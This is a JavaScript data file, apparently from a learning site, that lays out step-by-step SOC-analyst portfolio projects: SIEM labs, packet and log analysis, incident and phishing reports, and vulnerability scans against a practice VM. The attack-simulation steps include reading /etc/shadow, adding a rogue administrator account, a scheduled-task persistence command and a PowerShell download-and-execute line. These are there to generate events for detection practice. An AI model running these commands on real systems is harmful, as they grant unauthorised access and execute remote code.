const PROJECTS = [
  // ── PHASE 1 ──────────────────────────────────────────────────────────────
  {
    id: 1, phase: 1, color: "green",
    title: "Home SIEM lab setup",
    skills: "Monitoring & Alert Handling · Security Fundamentals",
    tools: "Elastic SIEM or Splunk Free · VirtualBox / VMware · Ubuntu 22.04",
    tags: [{ label: "Linux", color: "green" }, { label: "SIEM", color: "blue" }, { label: "Beginner", color: "gray" }],
    medium: '"How I built my first SIEM lab for $0"',
    steps: [
      {
        title: "Install VirtualBox",
        desc: "Go to virtualbox.org and download the free version for your OS. Install with all defaults. This software lets you run a fake computer inside your real one.",
        code: null
      },
      {
        title: "Download Ubuntu Server 22.04 LTS",
        desc: "Go to ubuntu.com/download/server and grab the ISO (about 1.5GB). Server edition is lighter and closer to real SOC environments.",
        code: null
      },
      {
        title: "Create and configure the VM",
        desc: "Open VirtualBox → New. Name: siem-lab, Type: Linux, Ubuntu 64-bit. RAM: 4GB minimum (8GB recommended), Storage: 25GB, Network: NAT. Attach the Ubuntu ISO and boot. Follow the installer — set a username and password.",
        code: null
      },
      {
        title: "Install Docker inside Ubuntu",
        desc: "Once Ubuntu is running, open the terminal and install Docker. This lets you run Elastic with one command.",
        code: `sudo apt update
sudo apt install docker.io docker-compose -y
sudo usermod -aG docker $USER
newgrp docker`
      },
      {
        title: "Create the Elastic Stack docker-compose file",
        desc: "Create a folder and write the compose file that launches Elasticsearch (storage) and Kibana (dashboard).",
        code: `mkdir ~/siem && cd ~/siem
nano docker-compose.yml

# Paste this content:
version: '3'
services:
  elasticsearch:
    image: docker.elastic.co/elasticsearch/elasticsearch:8.11.0
    environment:
      - discovery.type=single-node
      - xpack.security.enabled=false
      - ES_JAVA_OPTS=-Xms1g -Xmx1g
    ports:
      - "9200:9200"
    volumes:
      - esdata:/usr/share/elasticsearch/data
  kibana:
    image: docker.elastic.co/kibana/kibana:8.11.0
    ports:
      - "5601:5601"
    depends_on:
      - elasticsearch
    environment:
      - ELASTICSEARCH_HOSTS=http://elasticsearch:9200
volumes:
  esdata:`
      },
      {
        title: "Start Elastic and open Kibana",
        desc: "Run the stack, wait 2 minutes, then open your browser at http://localhost:5601 to see the Kibana dashboard.",
        code: `docker-compose up -d
# Wait ~2 minutes, then visit http://localhost:5601`
      },
      {
        title: "Install and configure Filebeat",
        desc: "Filebeat ships your Ubuntu logs into Elasticsearch automatically. Install it, point it at Elastic, then enable the system module.",
        code: `curl -L -O https://artifacts.elastic.co/downloads/beats/filebeat/filebeat-8.11.0-amd64.deb
sudo dpkg -i filebeat-8.11.0-amd64.deb
sudo nano /etc/filebeat/filebeat.yml
# Set: output.elasticsearch: hosts: ["localhost:9200"]

sudo filebeat modules enable system
sudo filebeat setup
sudo systemctl start filebeat
sudo systemctl enable filebeat`
      },
      {
        title: "Simulate suspicious activity",
        desc: "Generate real log events you can detect — failed logins, sudo usage, user creation.",
        code: `ssh wronguser@localhost       # Failed login
sudo ls /root                 # Sudo usage
sudo useradd testuser         # Account creation
sudo userdel testuser         # Account deletion`
      },
      {
        title: "Create your first detection rule",
        desc: "In Kibana → Security → Rules → Create new rule. Set index: filebeat-*, query: system.auth.ssh.event: Failed, condition: 3+ times in 1 minute. Name it 'Multiple failed SSH logins', severity: Medium.",
        code: null
      },
      {
        title: "Build a monitoring dashboard",
        desc: "Go to Dashboard → Create → Add visualization. Build: a line chart of failed logins over time, a count of sudo events, and a table of top source IPs.",
        code: null
      }
    ],
    challenges: [
      {
        problem: "Kibana won't load in the browser",
        fix: "Run: docker-compose logs kibana — the most common cause is Elasticsearch not being ready. Wait 2 more minutes and try again. Also confirm Elastic is up with: curl localhost:9200"
      },
      {
        problem: "Filebeat isn't sending logs",
        fix: "Check: sudo systemctl status filebeat. Look for 'connection refused' errors — it means Elastic isn't running yet. Start Docker first, then restart Filebeat: sudo systemctl restart filebeat"
      },
      {
        problem: "VM is too slow or freezes",
        fix: "Reduce Docker memory in docker-compose.yml: change ES_JAVA_OPTS=-Xms512m -Xmx512m. Also close other apps on your host machine while the VM is running."
      },
      {
        problem: "No data showing in Kibana Discover",
        fix: "Make sure the index pattern is set to filebeat-*. Go to Stack Management → Index Patterns and create it if missing. Also check the time range — set it to 'Last 1 hour'."
      }
    ],
    mediumTips: [
      "Screenshot every step — Kibana dashboard, your detection rule firing, the Filebeat config",
      "Explain what each Event ID means in plain English (4625 = failed login, etc.)",
      "Add a 'What I learned' section at the end — employers read these",
      "Link your GitHub repo with your docker-compose.yml file"
    ]
  },

  {
    id: 2, phase: 1, color: "green",
    title: "Network traffic analysis with Wireshark",
    skills: "Tool Proficiency · Log Analysis",
    tools: "Wireshark · Malware Traffic Analysis PCAPs · tcpdump",
    tags: [{ label: "Wireshark", color: "green" }, { label: "PCAP", color: "blue" }, { label: "Beginner", color: "gray" }],
    medium: '"Analyzing real network traffic as a beginner SOC analyst"',
    steps: [
      {
        title: "Install Wireshark",
        desc: "Download Wireshark from wireshark.org for your OS. On Ubuntu: sudo apt install wireshark -y. When asked if non-root users can capture — select Yes.",
        code: `sudo apt install wireshark -y
sudo usermod -aG wireshark $USER
newgrp wireshark`
      },
      {
        title: "Download sample PCAP files",
        desc: "Go to malware-traffic-analysis.net and download 2–3 PCAP files. These contain real captured network traffic including malware communication — safe to analyze.",
        code: null
      },
      {
        title: "Open a PCAP and explore",
        desc: "File → Open → select your PCAP. Look at the Protocol column — you'll see HTTP, DNS, TCP, TLS. Click any packet to see the three-panel breakdown: frame, headers, raw data.",
        code: null
      },
      {
        title: "Use display filters to focus",
        desc: "The filter bar at the top is your most powerful tool. Practice these essential filters:",
        code: `http                     # All HTTP traffic
dns                      # All DNS queries
ip.addr == 192.168.1.1   # Traffic to/from specific IP
tcp.port == 80           # Traffic on port 80
http.request             # Only HTTP requests
http contains "login"    # HTTP with 'login' in body`
      },
      {
        title: "Follow TCP streams",
        desc: "Right-click any HTTP packet → Follow → TCP Stream. This reconstructs the full conversation between client and server. Look for credentials, file downloads, or commands sent over HTTP.",
        code: null
      },
      {
        title: "Export interesting objects",
        desc: "File → Export Objects → HTTP. Wireshark lists all files transferred over HTTP — images, scripts, executables. You can export and examine them.",
        code: null
      },
      {
        title: "Identify suspicious patterns",
        desc: "Look for: large amounts of DNS queries (data exfil), connections to unusual ports, base64-encoded data in HTTP, repeated connections to the same IP (C2 beaconing).",
        code: null
      },
      {
        title: "Document your findings",
        desc: "Write an analysis report: What IPs communicated? What protocols? Any suspicious patterns? What would you flag as an analyst? This is your Medium article content.",
        code: null
      }
    ],
    challenges: [
      {
        problem: "Wireshark says 'no interfaces found'",
        fix: "You need to add your user to the wireshark group: sudo usermod -aG wireshark $USER — then log out and log back in. Alternatively run with sudo: sudo wireshark"
      },
      {
        problem: "PCAP file won't open or is corrupt",
        fix: "Download the PCAP again — some sites zip them. Use: gunzip file.pcap.gz to extract. If still corrupt, try opening with tcpdump: tcpdump -r file.pcap | head -20"
      },
      {
        problem: "Too many packets, can't find anything",
        fix: "Start with Statistics → Protocol Hierarchy to see what's in the file. Then Statistics → Conversations to see top talkers. Filter down from there — don't try to read every packet."
      },
      {
        problem: "Can't understand what the traffic means",
        fix: "Use the 'Follow TCP Stream' trick — it shows the full human-readable conversation. Also Google the destination IP or domain — sites like VirusTotal and AbuseIPDB will tell you if it's malicious."
      }
    ],
    mediumTips: [
      "Include annotated Wireshark screenshots showing the suspicious traffic",
      "Explain your filter choices — why did you filter for DNS? What were you looking for?",
      "Use a before/after format: 'I saw X, which told me Y, so I did Z'",
      "Include the IOCs you found (IPs, domains, file hashes)"
    ]
  },

  {
    id: 3, phase: 1, color: "green",
    title: "Linux log analysis",
    skills: "Log Analysis · Security Fundamentals",
    tools: "Ubuntu VM · grep · awk · cut · Bash scripting",
    tags: [{ label: "Linux", color: "green" }, { label: "Bash", color: "blue" }, { label: "Beginner", color: "gray" }],
    medium: '"Reading Linux logs like a SOC analyst"',
    steps: [
      {
        title: "Understand the key Linux log files",
        desc: "Learn where logs live and what each file contains. These are the files you'll analyze on every Linux incident.",
        code: `/var/log/auth.log     # SSH logins, sudo, user accounts
/var/log/syslog       # General system events
/var/log/kern.log     # Kernel messages
/var/log/apache2/     # Web server access and errors
/var/log/dpkg.log     # Package installation history`
      },
      {
        title: "Simulate attacks to generate events",
        desc: "Generate real suspicious log entries on your Ubuntu VM so you have something to analyze.",
        code: `# Failed SSH logins
ssh baduser@localhost
# (try 5 times with wrong password)

# Sudo usage
sudo cat /etc/shadow

# New user creation
sudo useradd -m hacker
sudo passwd hacker

# Cron job modification (persistence)
crontab -e
# Add: * * * * * echo "test" >> /tmp/test.log`
      },
      {
        title: "Read logs with basic commands",
        desc: "Start with the fundamentals — reading, filtering, and counting log entries.",
        code: `# View the last 50 lines of auth log
sudo tail -50 /var/log/auth.log

# Real-time monitoring (like a live feed)
sudo tail -f /var/log/auth.log

# Search for failed logins
sudo grep "Failed password" /var/log/auth.log

# Count failed attempts
sudo grep "Failed password" /var/log/auth.log | wc -l`
      },
      {
        title: "Extract specific fields with awk and cut",
        desc: "Logs are structured text — learn to carve out just the fields you need.",
        code: `# Extract the IP address from failed SSH attempts
sudo grep "Failed password" /var/log/auth.log | awk '{print $11}'

# Extract timestamp + user from sudo events
sudo grep "sudo" /var/log/auth.log | awk '{print $1, $2, $3, $6}'

# Count unique IPs attempting login
sudo grep "Failed password" /var/log/auth.log | awk '{print $11}' | sort | uniq -c | sort -rn`
      },
      {
        title: "Write a bash detection script",
        desc: "Write a script that automatically flags suspicious activity. This becomes a portfolio artifact.",
        code: `#!/bin/bash
# soc_monitor.sh — Basic threat detection script

LOG="/var/log/auth.log"
THRESHOLD=5

echo "=== SOC Monitor Report ==="
echo "Time: $(date)"
echo ""

echo "--- Failed SSH Attempts (top IPs) ---"
grep "Failed password" $LOG | awk '{print $11}' | sort | uniq -c | sort -rn | head -10

echo ""
echo "--- Sudo Activity ---"
grep "sudo" $LOG | grep "COMMAND" | awk '{print $1, $2, $3, $NF}'

echo ""
echo "--- New User Accounts Created ---"
grep "new user" $LOG | awk '{print $1, $2, $3, $8}'

echo ""
echo "--- Brute Force Detection (>$THRESHOLD attempts from one IP) ---"
grep "Failed password" $LOG | awk '{print $11}' | sort | uniq -c | awk -v t=$THRESHOLD '$1 > t {print "ALERT: "$2" — "$1" attempts"}'`
      },
      {
        title: "Run and test your script",
        desc: "Make the script executable, run it, and review the output. Fix any errors.",
        code: `chmod +x soc_monitor.sh
sudo ./soc_monitor.sh

# Save output to a report file
sudo ./soc_monitor.sh > report_$(date +%Y%m%d).txt`
      },
      {
        title: "Install and explore logwatch (bonus)",
        desc: "Logwatch is a tool that automatically summarizes logs. Installing it shows you how real monitoring tools work.",
        code: `sudo apt install logwatch -y
sudo logwatch --output stdout --format text --range today`
      }
    ],
    challenges: [
      {
        problem: "Permission denied reading log files",
        fix: "Prepend sudo to your commands: sudo grep 'Failed' /var/log/auth.log. Alternatively add your user to the adm group: sudo usermod -aG adm $USER"
      },
      {
        problem: "auth.log is empty or doesn't exist",
        fix: "On newer Ubuntu (22.04+) logs may be in journald instead. Use: sudo journalctl -u ssh --since '1 hour ago' to read SSH logs. Or install rsyslog: sudo apt install rsyslog -y"
      },
      {
        problem: "awk command prints wrong columns",
        fix: "Log formats can vary. Print all columns first to count: grep 'Failed' /var/log/auth.log | head -1 | awk '{for(i=1;i<=NF;i++) print i, $i}' — this numbers every field so you find the right one."
      },
      {
        problem: "Script throws syntax errors",
        fix: "Check your script with: bash -n soc_monitor.sh (dry run, no execution). Common issues: missing quotes around variables, missing spaces in [ ] conditions, wrong shebang line."
      }
    ],
    mediumTips: [
      "Show the raw log line and then walk through exactly what each field means",
      "Include your bash script in a GitHub Gist and link it in the article",
      "Show a 'before' (messy log) and 'after' (your script's clean output) screenshot",
      "Mention the real-world context — what attack does this activity map to?"
    ]
  },

  // ── PHASE 2 ──────────────────────────────────────────────────────────────
  {
    id: 4, phase: 2, color: "amber",
    title: "Incident triage simulation",
    skills: "Incident Triage · Communication & Documentation",
    tools: "CyberDefenders · Blue Team Labs Online · Any.Run",
    tags: [{ label: "Incident Response", color: "amber" }, { label: "Documentation", color: "blue" }, { label: "Intermediate", color: "amber" }],
    medium: '"My first incident triage — step-by-step walkthrough"',
    steps: [
      {
        title: "Set up your accounts",
        desc: "Register free accounts on CyberDefenders (cyberdefenders.org) and Blue Team Labs Online (blueteamlabs.online). Both have free tiers with real incident scenarios.",
        code: null
      },
      {
        title: "Choose a starter challenge",
        desc: "On CyberDefenders: start with 'BlueSky' or 'PacketMaze'. On BTLO: start with 'The Report' or 'Phishing Analysis'. These are designed for beginners.",
        code: null
      },
      {
        title: "Read the scenario carefully",
        desc: "Every challenge gives you a brief describing the incident. Write down: What is the reported problem? What assets are involved? What timeframe? This is your scope definition.",
        code: null
      },
      {
        title: "Classify and prioritize the incident",
        desc: "Before investigating, assign severity using this framework:",
        code: `Severity P1 (Critical): Active breach, data being exfiltrated, ransomware spreading
Severity P2 (High):     Confirmed compromise of a single system
Severity P3 (Medium):   Suspicious activity, possible intrusion
Severity P4 (Low):      Policy violation, failed attack attempt

Incident Types:
- Malware infection
- Unauthorized access
- Data exfiltration
- Phishing / social engineering
- Denial of service`
      },
      {
        title: "Investigate the evidence",
        desc: "Work through logs, PCAPs, or memory dumps provided. Document every finding with a timestamp. Never guess — only write what the evidence shows.",
        code: null
      },
      {
        title: "Build your incident timeline",
        desc: "A timeline is the core artifact of any triage. Format it like this:",
        code: `[TIMELINE FORMAT]
2024-01-15 09:14:22  Initial phishing email received by user jsmith@corp.com
2024-01-15 09:17:08  User clicked malicious link: http://evil.example.com/payload.zip
2024-01-15 09:17:44  Malware dropped to: C:\\Users\\jsmith\\AppData\\Local\\payload.exe
2024-01-15 09:18:01  C2 beacon to 185.220.101.45:443 established
2024-01-15 09:22:15  Lateral movement attempt — failed login to FILESERVER01`
      },
      {
        title: "Write the incident report",
        desc: "This is your deliverable. Structure it professionally — this format is used in real SOCs.",
        code: `INCIDENT REPORT
===============
Date: [Date]
Analyst: [Your name]
Severity: P2 - High
Status: Contained

EXECUTIVE SUMMARY
One sentence: what happened and the impact.

TIMELINE OF EVENTS
[Your timeline from Step 6]

INDICATORS OF COMPROMISE (IOCs)
IPs:      185.220.101.45
Domains:  evil.example.com
Hashes:   a1b2c3d4e5f6... (SHA256 of malware)
Files:    C:\\Users\\jsmith\\AppData\\Local\\payload.exe

ROOT CAUSE
How the attacker got in.

CONTAINMENT ACTIONS
What was done to stop the spread.

RECOMMENDATIONS
How to prevent this in future.`
      }
    ],
    challenges: [
      {
        problem: "Don't know how to start analyzing a PCAP in a challenge",
        fix: "Open in Wireshark and go Statistics → Protocol Hierarchy first. Then Conversations. This gives you the big picture before diving into individual packets. Look for the outlier — the protocol or IP that doesn't belong."
      },
      {
        problem: "Can't figure out what the malware is doing",
        fix: "Copy any suspicious file hashes, IPs, or domain names into VirusTotal (virustotal.com) and Any.Run (any.run). These free tools will tell you what the malware does without you having to reverse it yourself."
      },
      {
        problem: "Incident report sounds too casual",
        fix: "Write in passive voice and avoid 'I'. Instead of 'I found that the malware...' write 'Analysis of the artifact indicates that the malware...' SOC reports are formal technical documents."
      },
      {
        problem: "Stuck on a challenge question",
        fix: "CyberDefenders has a community Discord and challenge-specific discussion threads. Blue Team Labs has a hints system. Check those — using community resources is a real analyst skill."
      }
    ],
    mediumTips: [
      "Walk through your thought process — what did you look at first and why?",
      "Include your actual incident report as a formatted block in the article",
      "Explain what the attacker's goal was — this shows threat actor thinking",
      "Link to the challenge so readers can try it themselves"
    ]
  },

  {
    id: 5, phase: 2, color: "amber",
    title: "Threat intelligence dashboard",
    skills: "Basic Threat Analysis · Tool Proficiency",
    tools: "MISP · OpenCTI · MITRE ATT&CK Navigator · VirusTotal",
    tags: [{ label: "MITRE ATT&CK", color: "amber" }, { label: "IOC", color: "blue" }, { label: "Intermediate", color: "amber" }],
    medium: '"How SOC analysts use threat intelligence — a practical demo"',
    steps: [
      {
        title: "Understand the core concepts",
        desc: "Threat Intelligence is information about attackers — who they are, what tools they use, how they operate. IOC = Indicator of Compromise (IPs, hashes, domains). TTP = Tactics, Techniques, Procedures (how attackers behave).",
        code: null
      },
      {
        title: "Explore the MITRE ATT&CK framework",
        desc: "Go to attack.mitre.org. This is the bible of attacker behavior. Spend 30 minutes clicking through Tactics (columns) and Techniques (cells). Understand: Initial Access → Execution → Persistence → Privilege Escalation → Defense Evasion → Discovery → Lateral Movement → Exfiltration.",
        code: null
      },
      {
        title: "Use the ATT&CK Navigator",
        desc: "Go to mitre-attack.github.io/attack-navigator. This lets you color in techniques used by specific threat actors. Search for a known group like APT29 or Lazarus Group and visualize their TTPs.",
        code: null
      },
      {
        title: "Collect IOCs from threat feeds",
        desc: "Pull real threat data from free public sources:",
        code: `Free IOC sources:
- abuse.ch (malware hashes, malicious IPs)
- AlienVault OTX: otx.alienvault.com (threat pulses)
- Feodo Tracker: feodotracker.abuse.ch (botnet C2 IPs)
- URLhaus: urlhaus.abuse.ch (malicious URLs)
- ThreatFox: threatfox.abuse.ch (IOCs with context)`
      },
      {
        title: "Install MISP (locally) or use OpenCTI cloud",
        desc: "MISP is a threat sharing platform. Install it with Docker or use the OpenCTI demo at demo.opencti.io (free registration). Use it to organize your collected IOCs.",
        code: `# Install MISP with Docker
git clone https://github.com/MISP/misp-docker
cd misp-docker
cp template.env .env
docker-compose pull
docker-compose up -d`
      },
      {
        title: "Build a threat intelligence report",
        desc: "Pick one threat actor (e.g. APT28 / Fancy Bear). Research them using MITRE ATT&CK, write up: who they target, their known TTPs, IOCs associated with them, and how you'd tune your SIEM rules to detect them.",
        code: null
      },
      {
        title: "Check IOCs against your SIEM",
        desc: "Take the IOCs you collected and search for them in your Elastic SIEM from Project 1. This is real threat hunting.",
        code: `# In Kibana Discover, search for known malicious IPs:
destination.ip: "185.220.101.45" OR source.ip: "185.220.101.45"

# Search for known malicious domains in DNS logs:
dns.question.name: "*.evil-domain.com"`
      }
    ],
    challenges: [
      {
        problem: "MISP is too complex to set up",
        fix: "Use OpenCTI's free demo environment at demo.opencti.io instead — it's a cloud version requiring just a login. Or use MITRE ATT&CK Navigator directly (no install needed) plus a spreadsheet to track IOCs manually."
      },
      {
        problem: "Don't know which threat actor to research",
        fix: "Go to attack.mitre.org/groups — sorted list of all tracked groups. Pick one that targets your country or industry. APT29 (Russia) and Lazarus Group (North Korea) have the most documented techniques, making them ideal for beginners."
      },
      {
        problem: "IOC feeds have too much data to process",
        fix: "Don't try to ingest everything. Pick ONE feed (e.g. Feodo Tracker for botnet IPs) and focus on understanding what each field means before adding more sources."
      }
    ],
    mediumTips: [
      "Include a screenshot of the ATT&CK Navigator heatmap with TTPs highlighted",
      "Explain in plain English what each TTP means for a defender",
      "Show how one IOC connects to a technique connects to a threat actor — the chain of intelligence",
      "Include a 'how to use this in your SIEM' section at the end"
    ]
  },

  {
    id: 6, phase: 2, color: "amber",
    title: "Vulnerability scan lab",
    skills: "Tool Proficiency · Security Fundamentals",
    tools: "Nmap · Nessus Essentials (free) · Metasploitable 2",
    tags: [{ label: "Nmap", color: "blue" }, { label: "Nessus", color: "amber" }, { label: "Metasploit", color: "red" }],
    medium: '"From scan to report — a vulnerability assessment walkthrough"',
    steps: [
      {
        title: "Set up Metasploitable 2 as target VM",
        desc: "Metasploitable is an intentionally vulnerable Linux VM — safe and legal to attack. Download it from SourceForge (search 'Metasploitable 2'). Import into VirtualBox. Set its network to 'Host-Only Adapter' so it can only talk to your other VMs, not the internet.",
        code: null
      },
      {
        title: "Install Nmap on your Ubuntu VM",
        desc: "Nmap is the industry-standard network scanner. Every SOC analyst must know it.",
        code: `sudo apt install nmap -y`
      },
      {
        title: "Find Metasploitable's IP address",
        desc: "Boot Metasploitable — it shows the IP on login screen. Or discover it with Nmap:",
        code: `# Discover hosts on the Host-Only network (usually 192.168.56.x)
sudo nmap -sn 192.168.56.0/24`
      },
      {
        title: "Run a basic Nmap scan",
        desc: "Start with a service scan. This tells you what is running on the target.",
        code: `# Basic scan — open ports and services
sudo nmap -sV 192.168.56.101

# Aggressive scan — OS detection + scripts + traceroute
sudo nmap -A 192.168.56.101

# Save results to a file
sudo nmap -sV -oN nmap_scan.txt 192.168.56.101`
      },
      {
        title: "Install Nessus Essentials (free)",
        desc: "Go to tenable.com/products/nessus/nessus-essentials and register for a free activation code. Download and install Nessus. It finds vulnerabilities by name and CVE number.",
        code: `# After downloading the .deb file:
sudo dpkg -i Nessus-10.x.x-ubuntu1404_amd64.deb
sudo systemctl start nessusd
# Open browser: https://localhost:8834`
      },
      {
        title: "Run a Nessus scan on Metasploitable",
        desc: "In the Nessus web UI: New Scan → Basic Network Scan → enter Metasploitable's IP → Launch. Wait 10–15 minutes. You'll see dozens of vulnerabilities organized by severity.",
        code: null
      },
      {
        title: "Write the vulnerability report",
        desc: "Document findings in a professional format. Include severity, CVE number, description, and remediation for the top 5 critical vulnerabilities found.",
        code: `VULNERABILITY REPORT
====================
Target: 192.168.56.101 (Metasploitable 2)
Scan Date: [Date]
Scanner: Nessus Essentials + Nmap

SUMMARY
Critical: 12 | High: 8 | Medium: 15 | Low: 6

TOP VULNERABILITIES:
1. CVE-XXXX-XXXX — [Service] — CRITICAL
   Description: ...
   Evidence: Port 21 (FTP) allows anonymous login
   Remediation: Disable anonymous FTP access`
      }
    ],
    challenges: [
      {
        problem: "Nmap can't reach Metasploitable",
        fix: "Check network settings. Both VMs must be on 'Host-Only Adapter' (the same adapter). In VirtualBox: File → Host Network Manager → make sure vboxnet0 exists. Then set both VMs to use it."
      },
      {
        problem: "Nessus activation code not working",
        fix: "Check spam folder for the email. The free Essentials code only allows scanning 16 IPs. If activation fails, try the 7-day trial. Alternatively use OpenVAS (free, no code needed): sudo apt install openvas -y"
      },
      {
        problem: "Nessus scan takes too long or crashes",
        fix: "Reduce scan intensity: in the scan settings, change 'Max simultaneous checks per host' from 5 to 2. Also ensure your Ubuntu VM has at least 2GB RAM free when running Nessus."
      }
    ],
    mediumTips: [
      "Show the Nessus risk matrix screenshot with color-coded severities",
      "Explain what CVE numbers mean and where to look them up (nvd.nist.gov)",
      "Include one full vulnerability write-up from start to remediation",
      "Discuss the difference between a vulnerability scan and a penetration test"
    ]
  },

  {
    id: 7, phase: 2, color: "amber",
    title: "Phishing email analysis",
    skills: "Incident Triage · Basic Threat Analysis",
    tools: "PhishTank · Any.Run · MXToolbox · VirusTotal",
    tags: [{ label: "Phishing", color: "red" }, { label: "IOC Extraction", color: "blue" }, { label: "Intermediate", color: "amber" }],
    medium: '"How I analyze phishing emails — a SOC analyst\'s approach"',
    steps: [
      {
        title: "Get phishing email samples",
        desc: "Never use real phishing emails from your inbox — get curated samples from safe sources.",
        code: `Safe phishing sample sources:
- PhishTank: phishtank.org (database of phishing URLs)
- Any.Run: app.any.run (sandbox with phishing samples)
- URLhaus: urlhaus.abuse.ch
- PhishingKitTracker on GitHub
- Email-samples on GitHub (search it)`
      },
      {
        title: "Analyze email headers",
        desc: "Email headers reveal the true path of an email. Open the raw source and look for the Received chain, SPF, DKIM, and DMARC results.",
        code: `Key headers to check:
Return-Path:      — actual sender address (often spoofed)
Received:         — server hop chain (read bottom to top)
X-Originating-IP: — original sender IP
Authentication-Results:
  spf=fail        — sender domain doesn't match
  dkim=fail       — email was tampered with
  dmarc=fail      — email fails domain policy

# Paste headers into: mxtoolbox.com/EmailHeaders`
      },
      {
        title: "Extract and defang IOCs",
        desc: "Collect all suspicious indicators. Always DEFANG URLs and IPs before sharing — this prevents accidental clicks.",
        code: `# Defanging format:
http://evil.com    →  hxxp://evil[.]com
192.168.1.1        →  192[.]168[.]1[.]1
user@evil.com      →  user[@]evil[.]com

# Extract from headers:
- Source IP addresses
- Reply-To email addresses
- URLs in email body
- Attachment filenames and hashes`
      },
      {
        title: "Check IOCs against threat intel",
        desc: "Run every IOC through lookup tools to determine if they're known malicious.",
        code: `Tools to use:
- VirusTotal (virustotal.com)    — file hashes, URLs, IPs, domains
- URLScan.io (urlscan.io)        — safe URL scanning with screenshots
- AbuseIPDB (abuseipdb.com)     — IP reputation
- MXToolbox (mxtoolbox.com)     — domain and email blacklists
- any.run (app.any.run)          — sandbox URL/file analysis`
      },
      {
        title: "Safely analyze any URLs",
        desc: "NEVER click links directly. Use a sandboxed browser to visit phishing URLs.",
        code: `Options:
1. URLScan.io — paste URL, it visits and screenshots it
2. Any.Run    — full interactive sandbox
3. Joe Sandbox — automated malware analysis (free tier)
4. Browser in a dedicated VM with no important data`
      },
      {
        title: "Analyze any attachments",
        desc: "If the email has an attachment, hash it and analyze safely. Never open on your main machine.",
        code: `# Get file hash (in Linux)
sha256sum suspicious_file.pdf
md5sum suspicious_file.pdf

# Submit hash to VirusTotal
# Or upload to any.run sandbox for full behavioral analysis

# Check file type (don't trust the extension)
file suspicious_file.pdf`
      },
      {
        title: "Write the phishing triage report",
        desc: "Complete a structured report — this is what you'd hand off to the next tier or security team.",
        code: `PHISHING TRIAGE REPORT
======================
Date: [Date]
Analyst: [Name]
Verdict: MALICIOUS / SUSPICIOUS / BENIGN

SUMMARY
Brief description of the phishing attempt.

EMAIL METADATA
From:        spoofed@legitimate-looking.com
Reply-To:    attacker@evil.com
Subject:     "Urgent: Your account will be suspended"
SPF:         FAIL
DKIM:        FAIL

INDICATORS OF COMPROMISE
URLs:    hxxp://phishing-site[.]com/steal-creds
IPs:     185[.]220[.]101[.]45
Hashes:  a1b2c3... (SHA256)

ATTACK TYPE
Credential harvesting / BEC / Malware delivery

RECOMMENDED ACTIONS
- Block sender domain at email gateway
- Block IOC IPs/URLs in firewall/proxy
- Notify affected users
- Reset credentials if user clicked`
      }
    ],
    challenges: [
      {
        problem: "Can't find the raw email headers",
        fix: "In Gmail: open email → 3 dots menu → 'Show original'. In Outlook: File → Properties → Internet headers. In Thunderbird: View → Message Source. Always look for the full 'Received:' chain."
      },
      {
        problem: "URLScan or VirusTotal shows 'clean' for a known phishing link",
        fix: "Phishing pages often go offline quickly or check visitor IP to avoid sandboxes. Also check: when was it first submitted? If recent, databases may not have it yet. Try urlscan.io — it takes a live screenshot of the page."
      },
      {
        problem: "The phishing URL redirects to a different page",
        fix: "Multi-hop redirects are common in phishing. Use curl to trace them: curl -sI -L 'URL' | grep -i location — this shows every redirect hop. Track each intermediate URL."
      }
    ],
    mediumTips: [
      "Include a redacted screenshot of the phishing email with annotations",
      "Walk through why each header field matters — what does SPF FAIL actually mean?",
      "Show the VirusTotal and URLScan screenshots for your IOCs",
      "Include your full defanged IOC list at the end — readers can add them to blocklists"
    ]
  },

  // ── PHASE 3 ──────────────────────────────────────────────────────────────
  {
    id: 8, phase: 3, color: "red",
    title: "Windows Event Log analysis",
    skills: "Log Analysis · Security Fundamentals",
    tools: "Windows 10/11 VM · Event Viewer · Sysmon · SwiftOnSecurity config",
    tags: [{ label: "Windows", color: "blue" }, { label: "Event IDs", color: "red" }, { label: "Intermediate", color: "amber" }],
    medium: '"Windows Event IDs every SOC analyst must know"',
    steps: [
      {
        title: "Set up a Windows VM",
        desc: "Download a free Windows 10 evaluation ISO from microsoft.com/en-us/evalcenter/evaluate-windows-10-enterprise. Create a VM in VirtualBox with 4GB RAM, 50GB storage. Install and activate (evaluation lasts 90 days, renewable).",
        code: null
      },
      {
        title: "Install Sysmon for enhanced logging",
        desc: "Sysmon dramatically improves Windows logging. Install it with the SwiftOnSecurity config (industry standard).",
        code: `# Download Sysmon from Microsoft Sysinternals
# Download SwiftOnSecurity config from GitHub

# In PowerShell as Administrator:
Invoke-WebRequest -Uri "https://download.sysinternals.com/files/Sysmon.zip" -OutFile Sysmon.zip
Expand-Archive Sysmon.zip
Invoke-WebRequest -Uri "https://raw.githubusercontent.com/SwiftOnSecurity/sysmon-config/master/sysmonconfig-export.xml" -OutFile sysmon-config.xml

# Install with config
.\\Sysmon64.exe -accepteula -i sysmon-config.xml`
      },
      {
        title: "Learn the critical Event IDs",
        desc: "These are the Event IDs you must know by heart for Tier-1 interviews and daily work:",
        code: `ACCOUNT & AUTHENTICATION
4624  — Successful logon
4625  — Failed logon
4648  — Logon with explicit credentials (pass-the-hash indicator)
4720  — User account created
4722  — User account enabled
4725  — User account disabled
4726  — User account deleted
4732  — Member added to security-enabled local group
4756  — Member added to security-enabled universal group

PROCESS EXECUTION
4688  — New process created (with command line in Win 10+)
4689  — Process exited

PRIVILEGE & POLICY
4672  — Special privileges assigned to new logon
4698  — Scheduled task created
4702  — Scheduled task updated

KERBEROS (Active Directory)
4768  — Kerberos TGT requested
4771  — Kerberos pre-authentication failed
4769  — Kerberos service ticket requested

SYSMON EVENTS
1     — Process Create (with full command line)
3     — Network Connection
7     — Image Loaded (DLL)
11    — File Created
13    — Registry Value Set`
      },
      {
        title: "Simulate attack events",
        desc: "Generate the events you want to hunt by performing common attacker actions on your Windows VM.",
        code: `# In PowerShell as Administrator:

# Failed logins (trigger 4625)
net use \\\\localhost /user:baduser badpass

# Create a new user (trigger 4720, 4732)
net user hackersim Password123! /add
net localgroup administrators hackersim /add

# Scheduled task creation (trigger 4698)
schtasks /create /tn "Updater" /tr "cmd.exe /c whoami" /sc minute /mo 5

# Suspicious process (trigger 4688 + Sysmon Event 1)
powershell.exe -EncodedCommand <base64>
powershell.exe -exec bypass -c "IEX (New-Object Net.WebClient).DownloadString('http://example.com')"

# Clean up after
net user hackersim /delete
schtasks /delete /tn "Updater" /f`
      },
      {
        title: "Hunt in Event Viewer",
        desc: "Open Event Viewer (eventvwr.msc). Navigate: Windows Logs → Security. Use Filter Current Log (right panel) to filter by Event ID. Click each event and read the details panel.",
        code: null
      },
      {
        title: "Use PowerShell to query logs",
